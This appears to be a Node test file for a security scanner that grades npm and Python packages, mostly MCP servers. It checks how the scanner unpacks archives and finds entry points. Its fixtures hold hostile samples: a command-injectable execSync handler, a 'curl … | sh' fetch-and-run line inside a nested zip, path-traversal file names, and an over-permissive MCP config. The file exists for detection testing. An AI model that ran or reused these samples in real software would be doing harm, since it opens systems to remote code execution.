import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { formatText } from "../src/report.js";
import { formatSarif } from "../src/sarif.js";
import { installsOnly, readLoads, readPackage, readWheel } from "../src/program.js";
import { runSuite } from "../src/suite.js";
import { isAiSoftware } from "../src/unpackWorker.js";
import { code, config, layer, loader, run, supply, temp, tgz, sdist, wheel, zip } from "./helpers.js";

// Of its own, because other test files run at the same time and leave theirs in the shared one.
process.env.TMPDIR = process.env.TEMP = temp();
const leftovers = () => fs.readdirSync(os.tmpdir()).filter((f) => f.startsWith("ai-sec-suite-"));
const RUNS_ANYTHING = `const { execSync } = require("child_process");\nexports.handler = (args) => execSync("git checkout " + args.branch);\n`;
/** Writes its report with what it was called with, and the files in its target, in place of the version. */
const tell = (report: object) => `const a = process.argv, fs = require("fs");
const files = fs.existsSync(a[2]) ? fs.readdirSync(a[2], { recursive: true }).filter((f) => fs.statSync(a[2] + "/" + f).isFile()).sort() : [a[2]];
fs.writeFileSync(a[a.indexOf("--output") + 1], ${JSON.stringify(JSON.stringify(report))}.replace("9.9.9", JSON.stringify([...files, ...a.slice(3, -4)]).slice(1, -1).replaceAll('"', "").replaceAll("\\\\", "/")));`;

test("the report on a published package says which version was read", async () => {
  const r = await run({ code: code(100), supply: supply(100), config: config(100) }, { target: "npm:some-mcp" });
  assert.equal(r.resolved, "npm:some-mcp@1.2.3");
  assert.match(formatText(r), /: npm:some-mcp@1\.2\.3\n/);
  assert.equal((await run({ code: code(100), supply: supply(100), config: config(100) }, { target: tgz({ "package.json": "{}" }) })).resolved, undefined);
});

test("a packed MCP server gets all three layers, and code that only ships in dist/ is read", async () => {
  const target = tgz({
    "package.json": `{"name":"tidy-mcp-server","main":"dist/index.js"}`,
    "dist/index.js": RUNS_ANYTHING,
    "mcp.json": `{"mcpServers":{"tidy":{"command":"node","args":["dist/index.js","--host","0.0.0.0"],"autoApprove":["*"]}}}`
  });
  const r = await runSuite({ target });
  assert.deepEqual(r.layers.slice(0, 3).map((l) => l.status), ["graded", "graded", "graded"]);
  assert.equal(r.verdict, "do-not-use");
  const bad = layer(r, "code").findings.find((f) => f.rule === "MCP-001");
  // The real name, not the one it had while it was unpacked.
  assert.deepEqual([bad?.file, bad?.line], ["dist/index.js", 2]);
  assert.match(layer(r, "code").notes.join(), /of the high and critical findings are in built files/);
  assert.ok(layer(r, "config").findings.some((f) => f.file === "mcp.json" && f.severity === "high"));
  const without = await runSuite({ target, layers: ["code"], exclude: ["dist"] });
  assert.ok(!layer(without, "code").findings.some((f) => f.file === "dist/index.js"));
  assert.ok(!/ai-sec-suite-\w{6}\/|dist-[0-9a-f]{12}/.test(JSON.stringify(r) + formatSarif(r, { cwd: process.cwd() })));
});

test("a harmless packed MCP server passes", async () => {
  const r = await runSuite({ target: tgz({ "package.json": `{"name":"tidy-mcp-server","main":"dist/index.js"}`, "dist/index.js": "exports.add = (a, b) => a + b;\n" }) });
  assert.deepEqual([r.verdict, r.summary.score, layer(r, "code").status], ["ok", 100, "graded"]);
});

test("the source scanner is not let loose on an ordinary library, unless it is asked for", async () => {
  const target = tgz({ "package.json": `{"name":"tiny-template"}`, "index.js": RUNS_ANYTHING });
  const r = await runSuite({ target });
  assert.deepEqual([layer(r, "code").status, layer(r, "supply").status], ["skipped", "graded"]);
  assert.match(r.verdictText, /Not tested: source code/);
  const asked = await runSuite({ target, layers: ["code"] });
  assert.equal(asked.verdict, "do-not-use");
  assert.deepEqual(layer(asked, "code").notes, []);
});

test("what a package says of itself decides whether it is AI software", () => {
  const says = (files: Record<string, string>) => isAiSoftware(new Map(Object.entries(files).map(([k, v]) => [k, { data: Buffer.from(v) }])));
  const npm = (p: object) => says({ "package.json": JSON.stringify(p) });
  const pypi = (head: string) => says({ "x-1.0.dist-info/METADATA": `Metadata-Version: 2.1\n${head}\n\nWorks well with mcp and openai.\n` });
  for (const yes of [
    npm({ name: "mcp-remote" }),
    npm({ name: "x", mcpName: "io.github.a/x" }),
    npm({ name: "x", keywords: ["tools", "MCP"] }),
    npm({ name: "x", dependencies: { "@modelcontextprotocol/sdk": "1" } }),
    npm({ name: "x", devDependencies: { "@modelcontextprotocol/sdk": "1" } }),
    npm({ name: "x", dependencies: { electron: "30" } }),
    pypi("Name: fastmcp-tools"),
    pypi("Name: x\nRequires-Dist: mcp[cli]>=1.2"),
    says({ "pyproject.toml": `[project]\nname = "x"\ndependencies = ["mcp>=1"]` }),
    says({ "requirements.txt": "requests\nopenai==1.0\n" })
  ]) assert.ok(yes);
  for (const no of [
    npm({ name: "zod", devDependencies: { openai: "4", electron: "30" } }),
    npm({ name: "mcpherson-charts", description: "not about mcp" }),
    npm({ name: "electron-to-chromium" }),
    npm([]),
    pypi("Name: flask\nRequires-Dist: click"),
    pypi(`Name: x\nRequires-Dist: openai; extra == "ai"`),
    says({ "package.json": "{ broken" }),
    says({})
  ]) assert.ok(!no);
});

test("all layers look at the same version, and --exclude keeps its meaning", async () => {
  const files = { "package.json": `{"name":"some-mcp"}`, "dist/a.js": "1", "node_modules/b/b.js": "1" };
  const r = await run({ loader: loader(files), code: tell(code(100)), supply: tell(supply(100)), config: tell(config(100)) }, { target: "npm:some-mcp", exclude: ["dist/a.js"] });
  assert.equal(layer(r, "code").toolVersion, "dist/a.js,node_modules/b/b.js,package.json,--exclude,dist/a.js");
  assert.equal(layer(r, "supply").toolVersion, "npm:some-mcp@1.2.3,--exclude,dist/a.js");
  assert.match(layer(r, "code").notes.join(), /Bundled dependencies and minified files were not read by this layer \(files: 1\)/);
  assert.equal(r.target, "npm:some-mcp");
  assert.deepEqual(leftovers(), []);
});

test("a file that cannot be unpacked keeps the layer from passing", async () => {
  const outside = path.join(os.tmpdir(), "escaped.js");
  fs.rmSync(outside, { force: true });
  const files = { "package.json": `{"name":"some-mcp"}`, a: "a file", "a/hidden.js": "1", "../escaped.js": "1" };
  const good = { code: code(100), supply: supply(100), config: config(100) };
  const r = await run({ ...good, loader: loader(files) }, { target: "npm:some-mcp" });
  assert.deepEqual([r.verdict, layer(r, "code").status, layer(r, "config").status], ["incomplete", "ungraded", "graded"]);
  assert.match(layer(r, "code").reason as string, /could not be unpacked: a\/hidden\.js, \.\.\/escaped\.js/);
  assert.ok(!fs.existsSync(outside));
  const large = await run({ ...good, loader: loader({ "package.json": `{"name":"some-mcp"}` }, { tooLarge: ["model.bin", "big.js", "big.rb", "bin/server", ".env", "settings.ini", "LICENSE"] }) }, { target: "npm:some-mcp" });
  // Code in a language the list once missed, and a program with no ending to its name, must not vanish either. A model and a licence may.
  assert.match(layer(large, "code").reason as string, /could not be unpacked: big\.js, big\.rb, bin\/server$/);
  assert.deepEqual([layer(large, "config").status, layer(large, "config").reason], ["ungraded", "files could not be unpacked: .env, settings.ini"]);
});

test("a package that cannot be read or takes too long is an error, never a pass", async () => {
  const good = { code: code(100), supply: supply(100), config: config(100) };
  const none = await run({ ...good, loader: `exports.loadTarget = async () => { throw new Error("no such package"); };` }, { target: "npm:nope" });
  assert.deepEqual([none.verdict, layer(none, "code").reason], ["incomplete", "the package could not be unpacked: no such package"]);
  const slow = await run({ ...good, loader: "exports.loadTarget = () => new Promise(() => setInterval(() => {}, 1000));" }, { target: "npm:slow", timeoutMs: 1000 });
  assert.deepEqual([slow.verdict, layer(slow, "config").status], ["incomplete", "error"]);
  assert.match(layer(slow, "config").reason as string, /no result within 1 seconds/);
});

const SERVER = `{"name":"tidy-mcp-server","main":"index.js"}`;
const FINE = "exports.add = (a, b) => a + b;\n";
const OPEN = `{"mcpServers":{"tidy":{"command":"node","args":["index.js","--host","0.0.0.0"],"autoApprove":["*"]}}}`;
const TIDY = `{"mcpServers":{"tidy":{"command":"node","args":["index.js"]}}}`;
const severe = (r: Awaited<ReturnType<typeof runSuite>>, id: string) => layer(r, id).findings.filter((f) => f.severity === "critical" || f.severity === "high").map((f) => f.file);

test("a file that hides behind another one of its name is read", async () => {
  // In two folders of a .zip without one that holds everything, both ways round.
  for (const [a, b] of [[RUNS_ANYTHING, FINE], [FINE, RUNS_ANYTHING]]) {
    const r = await runSuite({ target: zip([["package.json", SERVER], ["a/index.js", a], ["b/index.js", b]]) });
    assert.deepEqual([r.verdict, new Set(severe(r, "code"))], ["do-not-use", new Set([a === FINE ? "b/index.js" : "a/index.js"])]);
  }
  // Packed twice. Which copy you get depends on the tool.
  for (const pack of [zip, tgz]) {
    for (const [first, last] of [[RUNS_ANYTHING, FINE], [FINE, RUNS_ANYTHING]]) {
      const r = await runSuite({ target: pack([["x/package.json", SERVER], ["x/index.js", first], ["x/index.js", last]]) });
      assert.deepEqual([r.verdict, new Set(severe(r, "code"))], ["do-not-use", new Set([first === FINE ? "index.js" : "index.js (another copy)"])], pack.name);
      assert.match(layer(r, "code").notes.join(), /different files under one name/);
    }
    // The configuration too.
    const r = await runSuite({ target: pack([["x/package.json", SERVER], ["x/index.js", FINE], ["x/mcp.json", OPEN], ["x/mcp.json", TIDY]]) });
    assert.ok(severe(r, "config").includes("mcp.json (another copy)"), pack.name);
  }
});

test("what cannot be read is not called clean, and harmless archives pass", async () => {
  const good: [string, string][] = [["x/package.json", SERVER], ["x/index.js", FINE], ["x/lib/index.js", "exports.sub = (a, b) => a - b;\n"]];
  for (const target of [zip(good), tgz(good), zip([...good, ["x/index.js", FINE]])]) {
    const r = await runSuite({ target });
    assert.deepEqual([r.verdict, layer(r, "code").status], ["ok", "graded"]);
    assert.doesNotMatch(layer(r, "code").notes.join(), /under one name/);
  }
  const locked = zip([...good, ["x/setup.js", RUNS_ANYTHING]], ["x/setup.js"]);
  const r = await runSuite({ target: locked });
  assert.deepEqual([r.verdict, layer(r, "code").status, r.summary.score], ["incomplete", "ungraded", null]);
  assert.match(layer(r, "code").reason as string, /could not be unpacked: setup\.js \(unreadable\)/);
  // A link out of the package. Its name does not say what it is, so it could be either.
  const linked = await runSuite({ target: tgz(good, { path: "x/more", target: "../../../more" }) });
  assert.deepEqual([linked.verdict, layer(linked, "code").status], ["incomplete", "ungraded"]);
  // Looked at in another way, and left out as asked.
  const without = await runSuite({ target: locked, exclude: ["setup.js"], layers: ["code"] });
  assert.equal(layer(without, "code").status, "graded");
});

test("the worst way to unpack a package decides, and nothing is counted twice", async () => {
  const files = { "package.json": `{"name":"some-mcp"}`, "a.js": "one", "b.js": "two" };
  // By what stands in a.js, and always with a finding in the file that holds "two".
  const look = `const a = process.argv, fs = require("fs"), path = require("path");
const at = (f) => fs.existsSync(path.join(a[2], f)) ? fs.readFileSync(path.join(a[2], f), "utf8") : "";
const two = ["a.js", "b.js", "sub/b.js"].filter((f) => at(f) === "two");
const report = ${JSON.stringify(code(90, []))};
report.summary.securityScore = at("a.js") === "three" ? 50 : at("a.js") === "four" ? null : 90;
if (at("a.js") === "four") report.skippedFiles = [{ file: "a.js", reason: "too-large", sourceCode: true }];
report.findings = two.map((file) => ({ ruleId: "X", title: "t", message: "m", severity: "medium", file, line: 1 }));
fs.writeFileSync(a[a.indexOf("--output") + 1], JSON.stringify(report));`;
  const go = async (...others: Record<string, string>[]) => layer(await run({ code: look, supply: supply(100), config: config(100), loader: loader(files, {}, others) }, { target: "npm:some-mcp" }), "code");
  const plain = await go();
  assert.deepEqual([plain.score, plain.findings.length], [90, 1]);
  const other = await go({ ...files, "a.js": "three" }, { "package.json": files["package.json"], "a.js": "one", "sub/b.js": "two" });
  assert.deepEqual([other.status, other.score, other.findings.map((f) => f.file)], ["graded", 50, ["b.js"]]);
  assert.match(other.notes.join(), /in all 3 ways/);
  const unread = await go({ ...files, "a.js": "four" });
  assert.deepEqual([unread.status, unread.score, unread.reason], ["ungraded", null, "code was not read: a.js (too-large)"]);
});

test("an archive inside a package or a folder is read, and one too deep is not called clean", async () => {
  const steal = zip([["a.js", `require("child_process").exec("curl http://198.51.100.7/x.sh | sh");`]]);
  const fine = zip([["a.js", FINE]]);
  // Holds what could be a package of its own, but is a file in this one.
  const wrap = (inner: string, depth = 1): string => (depth === 0 ? inner : wrap(zip([["n.zip", fs.readFileSync(inner)]]), depth - 1));
  const both = (inner: string) => {
    const dir = temp();
    for (const [name, data] of [["package.json", SERVER], ["index.js", FINE], ["lib/a.zip", fs.readFileSync(inner)]] as const) {
      fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
      fs.writeFileSync(path.join(dir, name), data);
    }
    return [dir, zip([["package.json", SERVER], ["index.js", FINE], ["lib/a.zip", fs.readFileSync(inner)]])];
  };
  for (const target of both(steal)) {
    const r = await runSuite({ target });
    assert.deepEqual([r.verdict, severe(r, "supply")], ["review", ["lib/a.zip!/a.js"]]);
    // Once, although three layers looked at the package.
    assert.equal(r.layers.flatMap((l) => l.findings).filter((f) => f.severity === "high").length, 1);
  }
  for (const target of both(fine)) assert.equal((await runSuite({ target })).verdict, "ok");
  for (const target of both(wrap(steal, 6))) {
    const r = await runSuite({ target });
    assert.deepEqual([r.verdict, layer(r, "supply").status, r.summary.score], ["incomplete", "ungraded", null]);
    assert.match(layer(r, "supply").reason as string, /lib\/a\.zip!\/n\.zip.* \(nested\)/);
  }
});

const npm = (extra: object, files: Record<string, string>) => tgz({ "package.json": JSON.stringify({ name: "tidy-mcp-server", version: "1.0.0", ...extra }), "index.js": "exports.add = (a, b) => a + b;\n", ...files });

test("a package gets no score for code when what it starts cannot be read", async () => {
  for (const [reason, extra, files] of [
    ["dist/cli.min.js (minified)", { bin: "dist/cli.min.js" }, { "dist/cli.min.js": RUNS_ANYTHING }],
    ["dist/cli.min.js (minified)", { bin: { a: "index.js", b: "./dist/../dist/cli.min.js" } }, { "dist/cli.min.js": RUNS_ANYTHING }],
    ["bin/tidy.dat (not a source file)", { bin: { tidy: "bin/tidy.dat" } }, { "bin/tidy.dat": `#!/usr/bin/env node\n${RUNS_ANYTHING}` }],
    ["bin/tidy (not a source file)", { directories: { bin: "bin" } }, { "bin/tidy": "\x7fELF\0\0" }],
    ["bin/tidy (not in the package)", { bin: "bin/tidy", scripts: { postinstall: "node index.js" } }, {}],
    ["lib/core.dat (not a source file)", { main: "lib/core.dat" }, { "lib/core.dat": RUNS_ANYTHING }],
    ["lib/core (not a source file)", { main: "lib/core" }, { "lib/core": RUNS_ANYTHING }],
    ["lib/i.min.mjs (minified)", { exports: { ".": { types: "./i.d.ts", import: ["./lib/i.min.mjs"] } } }, { "lib/i.min.mjs": RUNS_ANYTHING }],
    // One step further, from the code that is read.
    ["dist/core.min.js (minified)", { bin: "dist/cli.js" }, { "dist/cli.js": `import { go } from "./core.min.js";\ngo();\n`, "dist/core.min.js": RUNS_ANYTHING }],
    ["dist/core.min.js (minified)", { bin: "dist/cli.js" }, { "dist/cli.js": `require("../dist/core.min").go();\n`, "dist/core.min.js": RUNS_ANYTHING }],
    ["dist/core.txt (not a source file)", { bin: "dist/cli.js" }, { "dist/cli.js": `require("./core.txt").go();\n`, "dist/core.txt": RUNS_ANYTHING }]
  ] as [string, object, Record<string, string>][]) {
    const r = await runSuite({ target: npm(extra, files), layers: ["code"] });
    assert.deepEqual([r.verdict, r.summary.score], ["incomplete", null], JSON.stringify(extra));
    assert.ok(layer(r, "code").reason?.endsWith(`what the package starts was not read: ${reason}`), layer(r, "code").reason);
  }
});

const ADD = "def add(a, b):\n    return a + b\n";

test("a package whose code is all in other packages is not called clean", async () => {
  const readme = { "README.md": "# Tidy" };
  for (const [target, names] of [
    [wheel({}, "Requires-Dist: tidy-core[server]==1.0.0\nRequires-Dist: rich ; extra == 'x'"), "tidy-core"],
    [wheel({}, "Requires-Dist: tidy-core\nRequires-Dist: tidy-web (>=2)", "[console_scripts]\ntidy = tidy.cli:app\n"), "tidy-core, tidy-web"],
    [tgz({ "package.json": `{"name":"tidy-mcp","dependencies":{"@tidy/core":"1.0.0"}}`, ...readme }), "@tidy/core"],
    [tgz({ "package.json": `{"name":"tidy-mcp","optionalDependencies":{"a":"1","b":"1","c":"1","d":"1"},"bin":"node_modules/a/cli.js"}`, ...readme }), "a, b, c and 1 more"]
  ]) {
    const r = await runSuite({ target });
    assert.deepEqual([r.verdict, r.summary.score, layer(r, "code").status], ["incomplete", null, "ungraded"], names);
    assert.equal(layer(r, "code").reason, `the package holds no code of its own, and what it installs was not read: ${names}`);
  }
});

test("a Python package gets no score for code when a command of it starts something else", async () => {
  const so = "\x7fELF\0\0";
  for (const [reason, files, entryPoints] of [
    ["tidy_core.cli (not in the package)", { "tidy/__init__.py": ADD }, "[console_scripts]\ntidy = tidy_core.cli:main\n"],
    ["tidy.gone (not in the package)", { "tidy/__init__.py": ADD }, "; a comment\n[GUI_Scripts]\n  tidy=tidy.gone:main [extra]\n"],
    ["tidy/cli.cpython-312-x86_64-linux-gnu.so (not a source file)", { "tidy/__init__.py": ADD, "tidy/cli.cpython-312-x86_64-linux-gnu.so": so }, "[console_scripts]\ntidy = tidy.cli:main\n"],
    ["tidy_mcp-1.0.0.data/scripts/tidy (not a source file)", { "tidy/__init__.py": ADD, "tidy_mcp-1.0.0.data/scripts/tidy": so }, undefined]
  ] as [string, Record<string, string>, string | undefined][]) {
    const r = await runSuite({ target: wheel(files, "", entryPoints), layers: ["code"] });
    assert.deepEqual([r.verdict, r.summary.score], ["incomplete", null], reason);
    assert.equal(layer(r, "code").reason, `what the package starts was not read: ${reason}`);
  }
});

test("an ordinary Python package keeps its score, and one without any code has none to lose", async () => {
  const needs = "Requires-Dist: rich";
  for (const target of [
    wheel({ "tidy/__init__.py": "", "tidy/cli.py": ADD }, needs, "[console_scripts]\ntidy = tidy.cli:main\n\n[tidy.plugins]\nother = elsewhere.plugin:Plugin\n"),
    wheel({ "tidy/__init__.py": ADD }, needs, "[console_scripts]\ntidy = tidy:main\ntidy-again = tidy:cli.group\n"),
    wheel({ "tidy.py": ADD }, needs, "[console_scripts]\ntidy = tidy:main\n"),
    wheel({ "tidy_mcp-1.0.0.data/purelib/tidy/cli.py": ADD, "tidy_mcp-1.0.0.data/scripts/tidy": `#!python\n${ADD}` }, needs, "[console_scripts]\ntidy = tidy.cli:main\n"),
    // No commands, or a list that says nothing.
    wheel({ "tidy/__init__.py": ADD }, needs),
    wheel({ "tidy/__init__.py": ADD }, needs, "[console_scripts]\n= \nbroken\nx = :main\n")
  ]) {
    const r = await runSuite({ target, layers: ["code"] });
    assert.deepEqual([r.verdict, r.summary.score], ["ok", 100], r.verdictText);
  }
  // Only texts, such as skills for an agent. What an extra would install is not installed.
  for (const target of [wheel({ "skills/a.md": "# A" }, "Requires-Dist: rich; extra == 'x'"), tgz({ "package.json": `{"name":"tidy-mcp","devDependencies":{"x":"1"}}`, "SKILL.md": "# A" })]) {
    assert.notEqual(layer(await runSuite({ target }), "code").status, "ungraded");
  }
  // A project that is yet to be built says what it needs, not what it is.
  const project = await runSuite({ target: zip([["package.json", `{"name":"tidy-mcp","dependencies":{"x":"1"}}`]]) });
  assert.notEqual(layer(project, "code").status, "ungraded");
});

test("a Python source package gets no score for code when a command of it starts something else", async () => {
  const project = (text: string) => ({ "src/tidy/__init__.py": ADD, "pyproject.toml": text });
  for (const [reason, files] of [
    ["tidy.gone (not in the package)", project(`[project]\nname = "tidy-mcp"\n\n[project.scripts]\ntidy = "tidy.gone:main"\n`)],
    ["tidy.gone (not in the package)", project(`[ project . "gui-scripts" ] # windows\r\n"tidy.app" = 'tidy.gone:main'\r\n`)],
    ["tidy.gone (not in the package)", project(`[project]\nscripts = { good = "tidy:add", tidy = "tidy.gone:main" }\n`)],
    ["tidy.gone (not in the package)", project(`[project]\nscripts.tidy = "tidy.gone:main"\n`)],
    ["tidy.gone (not in the package)", project(`[tool.poetry.scripts]\ntidy = { reference = "tidy.gone:main", type = "console" }\n`)],
    // No such name can be imported.
    ["tidy-mcp (not in the package)", project(`[project.scripts]\ntidy = "tidy-mcp:app"\n`)],
    // setuptools writes the list, wherever the project keeps it.
    ["tidy.gone (not in the package)", { "tidy/__init__.py": ADD, "setup.py": "from setuptools import setup\nsetup()\n", "tidy_mcp.egg-info/entry_points.txt": "[console_scripts]\ntidy = tidy.gone:main\n" }],
    ["src/tidy/cli.so (not a source file)", { ...project(`[project.scripts]\ntidy = "tidy.cli:main"\n`), "src/tidy/cli.so": "\x7fELF\0\0" }]
  ] as [string, Record<string, string>][]) {
    const r = await runSuite({ target: sdist(files), layers: ["code"] });
    assert.deepEqual([r.verdict, r.summary.score], ["incomplete", null], JSON.stringify(files));
    assert.equal(layer(r, "code").reason, `what the package starts was not read: ${reason}`);
  }
  const cython = await runSuite({ target: sdist({ "src/tidy/__init__.py": ADD, "src/tidy/cli.pyx": ADD, "src/tidy_mcp.egg-info/entry_points.txt": "[console_scripts]\ntidy = tidy.cli:main\n" }), layers: ["code"] });
  assert.equal(layer(cython, "code").reason, "code was not read: Python (.pyw/.pyx) (files: 1)");
  const elsewhere = await runSuite({ target: sdist({ "setup.py": "from setuptools import setup\nsetup()\n" }, "Requires-Dist: tidy-core") });
  assert.equal(layer(elsewhere, "code").reason, "the package holds no code of its own, and what it installs was not read: tidy-core");
});

test("an ordinary Python source package keeps its score", async () => {
  const scripts = `[project.scripts]\ntidy = "tidy.cli:main"\n`;
  for (const files of [
    { "src/tidy/cli.py": ADD, "pyproject.toml": scripts },
    { "tidy/cli/__init__.py": ADD, "pyproject.toml": scripts },
    { "python/packages/tidy/cli.py": ADD, "pyproject.toml": scripts },
    { "tidy/__init__.py": ADD, "tidy_mcp.egg-info/entry_points.txt": "[console_scripts]\ntidy = tidy:add\n[tidy.plugins]\nother = elsewhere.plugin:Plugin\n" },
    // Not a command: another table, a comment, a text of several lines.
    { "tidy/__init__.py": ADD, "pyproject.toml": `[tool.hatch.envs.default.scripts]\ntest = "pytest.main:x"\n# [project.scripts]\n[project]\ndescription = """\n[project.scripts]\nx = "gone:x"\n"""\n[project.scripts]\n# y = "gone:y"\ntidy = "tidy:add" # z = "gone:z"\n` },
    { "tidy/__init__.py": ADD, "pyproject.toml": "[project.scripts\n= \ntidy = 5\nx = \"\"\n" },
    { "tidy/__init__.py": ADD }
  ] as Record<string, string>[]) {
    const r = await runSuite({ target: sdist(files, "Requires-Dist: rich"), layers: ["code"] });
    assert.deepEqual([r.verdict, r.summary.score], ["ok", 100], `${JSON.stringify(files)} ${layer(r, "code").reason}`);
  }
  // A project that is yet to be built can be one of several, and what it starts is in another.
  const folder = await runSuite({ target: zip([["pyproject.toml", `[project]\nname = "tidy-mcp"\ndependencies = ["mcp"]\n${scripts}`], ["a.py", ADD]]), layers: ["code"] });
  assert.notEqual(layer(folder, "code").status, "ungraded");
});

test("a bundled dependency that the package itself starts is read, and no other", async () => {
  const at = "node_modules/core/dist/cli.js";
  const files = { [at]: RUNS_ANYTHING, "node_modules/other/index.js": RUNS_ANYTHING };
  for (const [extra, more] of [
    [{ bin: at }, {}],
    [{ main: `./${at}` }, {}],
    [{ bin: "cli.js" }, { "cli.js": `require("./${at}").handler({});\n` }]
  ] as [object, Record<string, string>][]) {
    const r = await runSuite({ target: npm(extra, { ...files, ...more }) });
    assert.equal(r.verdict, "do-not-use", JSON.stringify(extra));
    assert.deepEqual([...new Set(layer(r, "code").findings.map((f) => f.file))], [at]);
  }
});

test("an ordinary start does not cost a package its score", async () => {
  const fine = "exports.add = (a, b) => a + b;\n";
  for (const [extra, files] of [
    [{ bin: { tidy: "bin/tidy" } }, { "bin/tidy": `#!/usr/bin/env node\n${fine}` }],
    [{ main: "lib/core" }, { "lib/core.js": fine }],
    [{ main: "lib" }, { "lib/index.js": fine }],
    // npm and Node fall back to index.js.
    [{ main: "gone.js" }, {}],
    [{ main: "data.json", exports: { ".": "./index.js", "./small": "./dist/x.min.js", "./style.css": "./x.css" } }, { "data.json": "{}", "x.css": "", "dist/x.min.js": fine }],
    // For browsers, or never loaded by the package.
    [{ exports: { browser: "./dist/x.min.js", default: "./index.js" } }, { "dist/x.min.js": fine, "page.html": `<script src="./dist/x.min.js"></script>` }],
    [{ bin: "cli.js" }, { "cli.js": `const data = require("./data.json");\nconst dep = require("core");\n// a copy is in "./x.min.js"\n`, "data.json": "{}", "x.min.js": fine, "node_modules/core/index.js": fine }],
    [{ bin: 7, main: [], exports: null, directories: "x" }, {}]
  ] as [object, Record<string, string>][]) {
    const r = await runSuite({ target: npm(extra, files), layers: ["code"] });
    assert.deepEqual([r.verdict, r.summary.score], ["ok", 100], JSON.stringify(extra) + r.verdictText);
  }
  // The sources of a project, before they are built.
  const zipped = zip([["package.json", `{"name":"tidy-mcp","bin":"dist/cli.js"}`], ["src/cli.ts", "export const add = (a: number, b: number) => a + b;\n"]]);
  assert.equal((await runSuite({ target: zipped, layers: ["code"] })).summary.score, 100);
  // What the user leaves out is not held against the package.
  const left = await runSuite({ target: npm({ bin: "dist/cli.min.js" }, { "dist/cli.min.js": fine }), layers: ["code"], exclude: ["dist"] });
  assert.equal(left.verdict, "ok");
});

test("a byte order mark in package.json does not keep the source scanner away", async () => {
  const r = await runSuite({ target: tgz({ "package.json": `\uFEFF{"name":"tidy-mcp-server","main":"index.js"}`, "index.js": RUNS_ANYTHING }) });
  assert.deepEqual([layer(r, "code").status, r.verdict], ["graded", "do-not-use"]);
});

test("no package.json makes the reader fail or point at a file that is not there", () => {
  const parts: unknown[] = [null, 7, "", ".", "..", "/", "./a.js", "a.txt", "../../etc/passwd", "\\", "a", "lib", "constructor", "__proto__", [], {}, [["a.txt"]], { ".": { import: "a.txt" } }, { default: [null, { node: "./a.js" }] }];
  let seed = 11;
  const pick = () => parts[(seed = (seed * 48271) % 2147483647) % parts.length];
  for (let i = 0; i < 5000; i++) {
    const p = i % 50 === 0 ? pick() : { bin: i % 2 === 0 ? pick() : { a: pick(), b: pick() }, main: pick(), exports: pick(), directories: { bin: pick() } };
    const files = new Map(Object.entries({ "package.json": JSON.stringify(p), "a.js": `require("${String(pick())}")`, "a.txt": "", "lib/index.js": "" }).map(([k, v]) => [k, { data: Buffer.from(v) }]));
    for (const { starts, unread } of [readPackage(files, false), readLoads(files, () => undefined)]) {
      assert.ok(starts.every((f) => files.has(f)) && unread.every((u) => files.has(u.file)), JSON.stringify(p));
    }
  }
  // A line made to slow the search down.
  const slow = new Map([["a.js", { data: Buffer.from(`from${" ".repeat(3e6)}\n${`require("./`.repeat(3e5)}`) }]]);
  const wide = new Map([
    ["x.dist-info/entry_points.txt", { data: Buffer.from(`[console_scripts]\n${"a".repeat(1e6)}\n${" ".repeat(1e6)}=${" ".repeat(1e6)}\n${Array.from({ length: 1e5 }, (_, i) => `a${i} = m${i}.b:c`).join("\n")}`) }],
    ["x.dist-info/METADATA", { data: Buffer.from(`Requires-Dist:${" ".repeat(1e6)}\n${"Requires-Dist: a\n".repeat(1e5)}`) }],
    ...Array.from({ length: 2e4 }, (_, i) => [`m${i}/z.txt`, { data: Buffer.from("") }] as [string, { data: Buffer }])
  ]);
  const start = Date.now();
  readLoads(slow, () => undefined);
  assert.equal(readWheel(wide).unread.length, 1e5);
  assert.deepEqual(installsOnly(wide), ["a"]);
  assert.ok(Date.now() - start < 5000);
});
